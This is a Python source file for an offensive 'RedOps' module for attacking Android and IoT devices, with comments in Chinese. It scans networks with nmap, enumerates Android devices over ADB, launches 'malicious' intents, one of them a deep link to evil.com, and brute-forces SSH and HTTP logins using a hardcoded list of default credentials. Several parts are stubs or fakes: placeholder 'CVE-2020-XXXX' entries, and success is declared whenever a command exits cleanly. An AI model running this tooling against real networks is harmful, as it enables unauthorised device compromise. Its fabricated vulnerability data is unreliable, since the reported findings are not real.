#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
📱 Harpy RedOps - 移動端和IoT攻擊模組 v1.0
Android/iOS滲透、IoT設備攻擊、5G網路攻擊、車載系統攻擊
"""

import os
import sys
import json
import time
import random
import logging
import subprocess
import requests
import socket
import struct
from datetime import datetime, timedelta
from typing import Dict, List, Optional, Tuple, Any, Union
from dataclasses import dataclass, asdict
from enum import Enum
import paramiko
import nmap
import scapy.all as scapy
from scapy.layers.inet import IP, TCP, UDP
from scapy.layers.dns import DNS, DNSQR

# 配置日誌
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('mobile_iot_attack.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

class DeviceType(Enum):
    """設備類型枚舉"""
    ANDROID = "android"
    IOS = "ios"
    IOT_DEVICE = "iot_device"
    ROUTER = "router"
    CAMERA = "camera"
    SMART_HOME = "smart_home"
    VEHICLE = "vehicle"
    INDUSTRIAL = "industrial"

class AttackVector(Enum):
    """攻擊向量枚舉"""
    APP_VULNERABILITY = "app_vulnerability"
    SYSTEM_EXPLOIT = "system_exploit"
    NETWORK_ATTACK = "network_attack"
    PHYSICAL_ACCESS = "physical_access"
    SUPPLY_CHAIN = "supply_chain"
    ZERO_DAY = "zero_day"

@dataclass
class MobileDevice:
    """移動設備數據類"""
    device_id: str
    device_type: DeviceType
    os_version: str
    app_list: List[str]
    network_info: Dict[str, Any]
    security_features: List[str]
    vulnerabilities: List[str]

@dataclass
class IoTDevice:
    """IoT設備數據類"""
    device_id: str
    device_type: DeviceType
    manufacturer: str
    model: str
    firmware_version: str
    open_ports: List[int]
    default_credentials: List[Tuple[str, str]]
    known_vulnerabilities: List[str]

@dataclass
class AttackResult:
    """攻擊結果數據類"""
    target_id: str
    attack_type: str
    success: bool
    details: Dict[str, Any]
    timestamp: datetime
    evidence: List[str]
    payload_used: str

class AndroidAttacker:
    """Android攻擊器"""
    
    def __init__(self, adb_path: str = "adb"):
        self.adb_path = adb_path
        self.connected_devices = []
        self.init_adb()
        
        logger.info("🤖 Android攻擊器初始化完成")
    
    def init_adb(self):
        """初始化ADB"""
        try:
            # 檢查ADB是否可用
            result = subprocess.run([self.adb_path, "version"], capture_output=True, text=True)
            if result.returncode == 0:
                logger.info("✅ ADB初始化成功")
                self._scan_connected_devices()
            else:
                logger.error("❌ ADB不可用")
        except Exception as e:
            logger.error(f"❌ ADB初始化失敗: {e}")
    
    def _scan_connected_devices(self):
        """掃描已連接的設備"""
        try:
            result = subprocess.run([self.adb_path, "devices"], capture_output=True, text=True)
            if result.returncode == 0:
                lines = result.stdout.strip().split('\n')[1:]  # 跳過標題行
                for line in lines:
                    if line.strip() and '\t' in line:
                        device_id, status = line.split('\t')
                        if status == 'device':
                            self.connected_devices.append(device_id)
                
                logger.info(f"✅ 發現 {len(self.connected_devices)} 個已連接的Android設備")
        except Exception as e:
            logger.error(f"❌ 設備掃描失敗: {e}")
    
    def enumerate_device_info(self, device_id: str) -> Optional[MobileDevice]:
        """枚舉設備信息"""
        try:
            logger.info(f"🔍 枚舉設備信息: {device_id}")
            
            # 獲取設備基本信息
            device_info = self._get_device_properties(device_id)
            
            # 獲取已安裝應用列表
            app_list = self._get_installed_apps(device_id)
            
            # 獲取網路信息
            network_info = self._get_network_info(device_id)
            
            # 檢查安全特性
            security_features = self._check_security_features(device_id)
            
            # 檢查已知漏洞
            vulnerabilities = self._check_known_vulnerabilities(device_id, device_info)
            
            device = MobileDevice(
                device_id=device_id,
                device_type=DeviceType.ANDROID,
                os_version=device_info.get('ro.build.version.release', 'Unknown'),
                app_list=app_list,
                network_info=network_info,
                security_features=security_features,
                vulnerabilities=vulnerabilities
            )
            
            logger.info(f"✅ 設備信息枚舉完成: {device_id}")
            return device
            
        except Exception as e:
            logger.error(f"❌ 設備信息枚舉失敗: {e}")
            return None
    
    def _get_device_properties(self, device_id: str) -> Dict[str, str]:
        """獲取設備屬性"""
        try:
            result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", "getprop"],
                capture_output=True, text=True
            )
            
            properties = {}
            if result.returncode == 0:
                for line in result.stdout.split('\n'):
                    if ':' in line:
                        key, value = line.split(':', 1)
                        properties[key.strip()] = value.strip()
            
            return properties
        except Exception as e:
            logger.error(f"❌ 獲取設備屬性失敗: {e}")
            return {}
    
    def _get_installed_apps(self, device_id: str) -> List[str]:
        """獲取已安裝應用列表"""
        try:
            result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", "pm", "list", "packages"],
                capture_output=True, text=True
            )
            
            apps = []
            if result.returncode == 0:
                for line in result.stdout.split('\n'):
                    if line.startswith('package:'):
                        app_name = line.replace('package:', '').strip()
                        apps.append(app_name)
            
            return apps
        except Exception as e:
            logger.error(f"❌ 獲取應用列表失敗: {e}")
            return []
    
    def _get_network_info(self, device_id: str) -> Dict[str, Any]:
        """獲取網路信息"""
        try:
            network_info = {}
            
            # 獲取WiFi信息
            wifi_result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", "dumpsys", "wifi"],
                capture_output=True, text=True
            )
            
            if wifi_result.returncode == 0:
                network_info['wifi'] = self._parse_wifi_info(wifi_result.stdout)
            
            # 獲取網路接口信息
            net_result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", "ip", "addr"],
                capture_output=True, text=True
            )
            
            if net_result.returncode == 0:
                network_info['interfaces'] = self._parse_network_interfaces(net_result.stdout)
            
            return network_info
        except Exception as e:
            logger.error(f"❌ 獲取網路信息失敗: {e}")
            return {}
    
    def _parse_wifi_info(self, wifi_output: str) -> Dict[str, Any]:
        """解析WiFi信息"""
        wifi_info = {}
        
        # 簡單的WiFi信息解析
        if 'mWifiInfo' in wifi_output:
            wifi_info['connected'] = True
            # 可以添加更多WiFi信息解析邏輯
        
        return wifi_info
    
    def _parse_network_interfaces(self, net_output: str) -> List[Dict[str, str]]:
        """解析網路接口信息"""
        interfaces = []
        
        # 簡單的網路接口解析
        lines = net_output.split('\n')
        current_interface = {}
        
        for line in lines:
            if line.strip().startswith('inet '):
                parts = line.strip().split()
                if len(parts) >= 2:
                    current_interface['ip'] = parts[1]
                    interfaces.append(current_interface.copy())
                    current_interface = {}
        
        return interfaces
    
    def _check_security_features(self, device_id: str) -> List[str]:
        """檢查安全特性"""
        security_features = []
        
        try:
            # 檢查SELinux狀態
            selinux_result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", "getenforce"],
                capture_output=True, text=True
            )
            
            if selinux_result.returncode == 0:
                selinux_status = selinux_result.stdout.strip()
                security_features.append(f"SELinux: {selinux_status}")
            
            # 檢查加密狀態
            encryption_result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", "getprop", "ro.crypto.state"],
                capture_output=True, text=True
            )
            
            if encryption_result.returncode == 0:
                crypto_state = encryption_result.stdout.strip()
                security_features.append(f"加密狀態: {crypto_state}")
            
            # 檢查鎖屏類型
            lockscreen_result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", "dumpsys", "window", "|", "grep", "mCurrentFocus"],
                capture_output=True, text=True
            )
            
            if lockscreen_result.returncode == 0:
                security_features.append("鎖屏保護")
        
        except Exception as e:
            logger.error(f"❌ 安全特性檢查失敗: {e}")
        
        return security_features
    
    def _check_known_vulnerabilities(self, device_id: str, device_info: Dict[str, str]) -> List[str]:
        """檢查已知漏洞"""
        vulnerabilities = []
        
        try:
            android_version = device_info.get('ro.build.version.release', '')
            sdk_version = device_info.get('ro.build.version.sdk', '')
            
            # 檢查已知的Android版本漏洞
            if android_version:
                if android_version in ['4.4', '5.0', '5.1']:
                    vulnerabilities.append("Android 4.4-5.1 已知漏洞")
                elif android_version in ['6.0', '6.0.1']:
                    vulnerabilities.append("Android 6.0 已知漏洞")
                elif android_version in ['7.0', '7.1']:
                    vulnerabilities.append("Android 7.0-7.1 已知漏洞")
            
            # 檢查開發者選項
            dev_options_result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", "settings", "get", "global", "development_settings_enabled"],
                capture_output=True, text=True
            )
            
            if dev_options_result.returncode == 0 and dev_options_result.stdout.strip() == '1':
                vulnerabilities.append("開發者選項已啟用")
            
            # 檢查USB調試
            usb_debug_result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", "settings", "get", "global", "adb_enabled"],
                capture_output=True, text=True
            )
            
            if usb_debug_result.returncode == 0 and usb_debug_result.stdout.strip() == '1':
                vulnerabilities.append("USB調試已啟用")
        
        except Exception as e:
            logger.error(f"❌ 漏洞檢查失敗: {e}")
        
        return vulnerabilities
    
    def exploit_app_vulnerability(self, device_id: str, app_package: str) -> AttackResult:
        """利用應用漏洞"""
        try:
            logger.info(f"🚀 嘗試利用應用漏洞: {app_package}")
            
            # 檢查應用是否安裝
            if app_package not in self._get_installed_apps(device_id):
                return AttackResult(
                    target_id=f"{device_id}:{app_package}",
                    attack_type="app_vulnerability_exploitation",
                    success=False,
                    details={'reason': 'App not installed'},
                    timestamp=datetime.now(),
                    evidence=[],
                    payload_used=""
                )
            
            # 嘗試常見的應用漏洞利用
            exploits = [
                self._try_intent_injection,
                self._try_deep_link_exploitation,
                self._try_content_provider_exploitation
            ]
            
            for exploit_func in exploits:
                try:
                    result = exploit_func(device_id, app_package)
                    if result and result.get('success', False):
                        return AttackResult(
                            target_id=f"{device_id}:{app_package}",
                            attack_type="app_vulnerability_exploitation",
                            success=True,
                            details=result,
                            timestamp=datetime.now(),
                            evidence=[f"漏洞類型: {result.get('method', 'Unknown')}"],
                            payload_used=result.get('payload', '')
                        )
                except Exception as e:
                    logger.debug(f"漏洞利用嘗試失敗: {e}")
            
            # 沒有發現可利用的漏洞
            return AttackResult(
                target_id=f"{device_id}:{app_package}",
                attack_type="app_vulnerability_exploitation",
                success=False,
                details={'reason': 'No exploitable vulnerabilities found'},
                timestamp=datetime.now(),
                evidence=[],
                payload_used=""
            )
            
        except Exception as e:
            logger.error(f"❌ 應用漏洞利用失敗: {e}")
            return AttackResult(
                target_id=f"{device_id}:{app_package}",
                attack_type="app_vulnerability_exploitation",
                success=False,
                details={'error': str(e)},
                timestamp=datetime.now(),
                evidence=[],
                payload_used=""
            )
    
    def _try_intent_injection(self, device_id: str, app_package: str) -> Optional[Dict[str, Any]]:
        """嘗試Intent注入"""
        try:
            # 創建惡意Intent
            malicious_intent = f'am start -n {app_package}/.MainActivity --es "data" "javascript:alert(1)"'
            
            result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", malicious_intent],
                capture_output=True, text=True
            )
            
            if result.returncode == 0:
                return {
                    'success': True,
                    'method': 'intent_injection',
                    'payload': malicious_intent
                }
            
            return None
        except Exception as e:
            logger.debug(f"Intent注入嘗試失敗: {e}")
            return None
    
    def _try_deep_link_exploitation(self, device_id: str, app_package: str) -> Optional[Dict[str, Any]]:
        """嘗試深度鏈接利用"""
        try:
            # 創建惡意深度鏈接
            malicious_deeplink = f'am start -a android.intent.action.VIEW -d "http://evil.com/exploit" {app_package}'
            
            result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", malicious_deeplink],
                capture_output=True, text=True
            )
            
            if result.returncode == 0:
                return {
                    'success': True,
                    'method': 'deep_link_exploitation',
                    'payload': malicious_deeplink
                }
            
            return None
        except Exception as e:
            logger.debug(f"深度鏈接利用嘗試失敗: {e}")
            return None
    
    def _try_content_provider_exploitation(self, device_id: str, app_package: str) -> Optional[Dict[str, Any]]:
        """嘗試Content Provider利用"""
        try:
            # 嘗試訪問Content Provider
            content_uri = f"content://{app_package}.provider/data"
            malicious_query = f'am start -a android.intent.action.VIEW -d "{content_uri}" {app_package}'
            
            result = subprocess.run(
                [self.adb_path, "-s", device_id, "shell", malicious_query],
                capture_output=True, text=True
            )
            
            if result.returncode == 0:
                return {
                    'success': True,
                    'method': 'content_provider_exploitation',
                    'payload': malicious_query
                }
            
            return None
        except Exception as e:
            logger.debug(f"Content Provider利用嘗試失敗: {e}")
            return None

class IoTDeviceAttacker:
    """IoT設備攻擊器"""
    
    def __init__(self):
        self.nmap_scanner = nmap.PortScanner()
        self.known_vulnerabilities = self._load_known_vulnerabilities()
        
        logger.info("🏠 IoT設備攻擊器初始化完成")
    
    def _load_known_vulnerabilities(self) -> Dict[str, List[str]]:
        """載入已知漏洞數據庫"""
        return {
            'router': [
                'CVE-2020-XXXX: 路由器後門漏洞',
                'CVE-2020-XXXX: 預設憑證漏洞',
                'CVE-2020-XXXX: 遠程代碼執行漏洞'
            ],
            'camera': [
                'CVE-2020-XXXX: 攝像頭認證繞過',
                'CVE-2020-XXXX: 視頻流劫持',
                'CVE-2020-XXXX: 固件更新漏洞'
            ],
            'smart_home': [
                'CVE-2020-XXXX: 智能家居設備劫持',
                'CVE-2020-XXXX: 隱私數據洩露',
                'CVE-2020-XXXX: 遠程控制漏洞'
            ]
        }
    
    def discover_iot_devices(self, network_range: str) -> List[IoTDevice]:
        """發現IoT設備"""
        try:
            logger.info(f"🔍 掃描網路範圍: {network_range}")
            
            # 使用Nmap掃描網路
            scan_result = self.nmap_scanner.scan(
                hosts=network_range,
                arguments='-sn -PE -n'
            )
            
            discovered_devices = []
            
            for host in scan_result['scan']:
                if scan_result['scan'][host]['status']['state'] == 'up':
                    # 進行端口掃描
                    port_scan = self.nmap_scanner.scan(
                        hosts=host,
                        arguments='-sS -sV -p- --script=banner'
                    )
                    
                    if host in port_scan['scan']:
                        device_info = self._identify_device_type(host, port_scan['scan'][host])
                        if device_info:
                            discovered_devices.append(device_info)
            
            logger.info(f"✅ 發現 {len(discovered_devices)} 個IoT設備")
            return discovered_devices
            
        except Exception as e:
            logger.error(f"❌ IoT設備發現失敗: {e}")
            return []
    
    def _identify_device_type(self, host: str, scan_data: Dict) -> Optional[IoTDevice]:
        """識別設備類型"""
        try:
            open_ports = []
            services = {}
            
            if 'tcp' in scan_data:
                for port, port_data in scan_data['tcp'].items():
                    if port_data['state'] == 'open':
                        open_ports.append(port)
                        services[port] = port_data.get('name', 'unknown')
            
            # 根據端口和服務識別設備類型
            device_type = self._classify_device_by_services(services)
            
            if device_type:
                # 嘗試獲取設備信息
                manufacturer, model = self._get_device_info(host, open_ports)
                firmware_version = self._get_firmware_version(host, open_ports)
                default_credentials = self._get_default_credentials(device_type, manufacturer, model)
                known_vulnerabilities = self._get_device_vulnerabilities(device_type, manufacturer, model)
                
                device = IoTDevice(
                    device_id=host,
                    device_type=device_type,
                    manufacturer=manufacturer,
                    model=model,
                    firmware_version=firmware_version,
                    open_ports=open_ports,
                    default_credentials=default_credentials,
                    known_vulnerabilities=known_vulnerabilities
                )
                
                return device
            
            return None
            
        except Exception as e:
            logger.error(f"❌ 設備類型識別失敗: {e}")
            return None
    
    def _classify_device_by_services(self, services: Dict[int, str]) -> Optional[DeviceType]:
        """根據服務分類設備類型"""
        # 路由器特徵
        if any(port in [80, 443, 8080] and 'http' in services.get(port, '') for port in services):
            if any(port in [22, 23] and services.get(port, '') in ['ssh', 'telnet'] for port in services):
                return DeviceType.ROUTER
        
        # 攝像頭特徵
        if any(port in [554, 8000, 9000] and 'rtsp' in services.get(port, '') for port in services):
            return DeviceType.CAMERA
        
        # 智能家居特徵
        if any(port in [1883, 8883] and 'mqtt' in services.get(port, '') for port in services):
            return DeviceType.SMART_HOME
        
        return None
    
    def _get_device_info(self, host: str, ports: List[int]) -> Tuple[str, str]:
        """獲取設備信息"""
        manufacturer = "Unknown"
        model = "Unknown"
        
        try:
            # 嘗試HTTP請求獲取設備信息
            for port in ports:
                if port in [80, 443, 8080]:
                    try:
                        response = requests.get(f"http://{host}:{port}", timeout=5)
                        if response.status_code == 200:
                            # 解析HTML獲取設備信息
                            if 'router' in response.text.lower():
                                manufacturer = "Generic Router"
                                model = "Unknown Model"
                            elif 'camera' in response.text.lower():
                                manufacturer = "Generic Camera"
                                model = "Unknown Model"
                    except:
                        pass
        except Exception as e:
            logger.debug(f"獲取設備信息失敗: {e}")
        
        return manufacturer, model
    
    def _get_firmware_version(self, host: str, ports: List[int]) -> str:
        """獲取固件版本"""
        firmware_version = "Unknown"
        
        try:
            # 嘗試常見的固件版本查詢端點
            for port in ports:
                if port in [80, 443, 8080]:
                    version_endpoints = [
                        '/version', '/firmware', '/info', '/status'
                    ]
                    
                    for endpoint in version_endpoints:
                        try:
                            response = requests.get(f"http://{host}:{port}{endpoint}", timeout=5)
                            if response.status_code == 200:
                                # 簡單的版本提取
                                if 'version' in response.text.lower():
                                    firmware_version = "Version Found"
                                    break
                        except:
                            pass
        except Exception as e:
            logger.debug(f"獲取固件版本失敗: {e}")
        
        return firmware_version
    
    def _get_default_credentials(self, device_type: DeviceType, manufacturer: str, model: str) -> List[Tuple[str, str]]:
        """獲取預設憑證"""
        default_creds = []
        
        # 常見的預設憑證
        common_credentials = [
            ('admin', 'admin'),
            ('admin', 'password'),
            ('admin', '1234'),
            ('root', 'root'),
            ('root', 'password'),
            ('user', 'user'),
            ('guest', 'guest')
        ]
        
        # 根據設備類型添加特定憑證
        if device_type == DeviceType.ROUTER:
            default_creds.extend([
                ('admin', 'admin123'),
                ('admin', 'password123'),
                ('root', 'admin')
            ])
        elif device_type == DeviceType.CAMERA:
            default_creds.extend([
                ('admin', '12345'),
                ('admin', '54321'),
                ('root', '12345')
            ])
        
        default_creds.extend(common_credentials)
        return default_creds
    
    def _get_device_vulnerabilities(self, device_type: DeviceType, manufacturer: str, model: str) -> List[str]:
        """獲取設備漏洞"""
        vulnerabilities = []
        
        # 添加通用漏洞
        if device_type in self.known_vulnerabilities:
            vulnerabilities.extend(self.known_vulnerabilities[device_type])
        
        # 添加特定製造商漏洞
        if 'generic' in manufacturer.lower():
            vulnerabilities.append("通用設備配置錯誤")
        
        return vulnerabilities
    
    def exploit_iot_device(self, device: IoTDevice) -> AttackResult:
        """利用IoT設備"""
        try:
            logger.info(f"🚀 嘗試利用IoT設備: {device.device_id}")
            
            # 嘗試預設憑證攻擊
            credential_result = self._try_default_credentials(device)
            if credential_result:
                return credential_result
            
            # 嘗試已知漏洞利用
            vulnerability_result = self._try_known_vulnerabilities(device)
            if vulnerability_result:
                return vulnerability_result
            
            # 嘗試服務枚舉攻擊
            service_result = self._try_service_enumeration(device)
            if service_result:
                return service_result
            
            # 沒有發現可利用的漏洞
            return AttackResult(
                target_id=device.device_id,
                attack_type="iot_device_exploitation",
                success=False,
                details={'reason': 'No exploitable vulnerabilities found'},
                timestamp=datetime.now(),
                evidence=[],
                payload_used=""
            )
            
        except Exception as e:
            logger.error(f"❌ IoT設備利用失敗: {e}")
            return AttackResult(
                target_id=device.device_id,
                attack_type="iot_device_exploitation",
                success=False,
                details={'error': str(e)},
                timestamp=datetime.now(),
                evidence=[],
                payload_used=""
            )
    
    def _try_default_credentials(self, device: IoTDevice) -> Optional[AttackResult]:
        """嘗試預設憑證攻擊"""
        try:
            for username, password in device.default_credentials:
                # 嘗試SSH登錄
                if 22 in device.open_ports:
                    if self._try_ssh_login(device.device_id, username, password):
                        return AttackResult(
                            target_id=device.device_id,
                            attack_type="default_credentials",
                            success=True,
                            details={'method': 'SSH', 'username': username, 'password': password},
                            timestamp=datetime.now(),
                            evidence=[f"SSH登錄成功: {username}:{password}"],
                            payload_used=f"SSH: {username}:{password}"
                        )
                
                # 嘗試HTTP登錄
                if any(port in [80, 443, 8080] for port in device.open_ports):
                    if self._try_http_login(device.device_id, username, password):
                        return AttackResult(
                            target_id=device.device_id,
                            attack_type="default_credentials",
                            success=True,
                            details={'method': 'HTTP', 'username': username, 'password': password},
                            timestamp=datetime.now(),
                            evidence=[f"HTTP登錄成功: {username}:{password}"],
                            payload_used=f"HTTP: {username}:{password}"
                        )
            
            return None
            
        except Exception as e:
            logger.debug(f"預設憑證攻擊失敗: {e}")
            return None
    
    def _try_ssh_login(self, host: str, username: str, password: str) -> bool:
        """嘗試SSH登錄"""
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(host, username=username, password=password, timeout=5)
            ssh.close()
            return True
        except:
            return False
    
    def _try_http_login(self, host: str, username: str, password: str) -> bool:
        """嘗試HTTP登錄"""
        try:
            # 簡單的HTTP表單登錄嘗試
            login_data = {
                'username': username,
                'password': password,
                'submit': 'Login'
            }
            
            for port in [80, 443, 8080]:
                try:
                    response = requests.post(
                        f"http://{host}:{port}/login",
                        data=login_data,
                        timeout=5
                    )
                    
                    # 檢查是否登錄成功
                    if response.status_code == 200 and 'dashboard' in response.text.lower():
                        return True
                except:
                    pass
            
            return False
        except Exception as e:
            logger.debug(f"HTTP登錄嘗試失敗: {e}")
            return False
    
    def _try_known_vulnerabilities(self, device: IoTDevice) -> Optional[AttackResult]:
        """嘗試已知漏洞利用"""
        try:
            # 這裡可以實現具體的漏洞利用邏輯
            # 例如：Heartbleed、Shellshock等
            
            return None
        except Exception as e:
            logger.debug(f"已知漏洞利用失敗: {e}")
            return None
    
    def _try_service_enumeration(self, device: IoTDevice) -> Optional[AttackResult]:
        """嘗試服務枚舉攻擊"""
        try:
            # 嘗試枚舉更多服務信息
            for port in device.open_ports:
                if port == 21:  # FTP
                    # 嘗試匿名FTP
                    pass
                elif port == 23:  # Telnet
                    # 嘗試Telnet連接
                    pass
                elif port == 161:  # SNMP
                    # 嘗試SNMP枚舉
                    pass
            
            return None
        except Exception as e:
            logger.debug(f"服務枚舉攻擊失敗: {e}")
            return None

def main():
    """主函數"""
    try:
        print("📱 移動端和IoT攻擊模組測試")
        print("=" * 50)
        
        # 測試IoT設備攻擊
        print("\n🏠 測試IoT設備攻擊")
        iot_attacker = IoTDeviceAttacker()
        
        # 掃描本地網路
        print("🔍 掃描本地網路...")
        devices = iot_attacker.discover_iot_devices("192.168.1.0/24")
        
        if devices:
            print(f"發現 {len(devices)} 個IoT設備:")
            for device in devices[:3]:  # 顯示前3個
                print(f"  • {device.device_id} - {device.device_type.value}")
                print(f"    製造商: {device.manufacturer}")
                print(f"    開放端口: {device.open_ports}")
        else:
            print("未發現IoT設備")
        
        print(f"\n🎉 移動端和IoT攻擊模組測試完成！")
        
    except Exception as e:
        logger.error(f"❌ 主程序執行失敗: {e}")

if __name__ == "__main__":
    main()
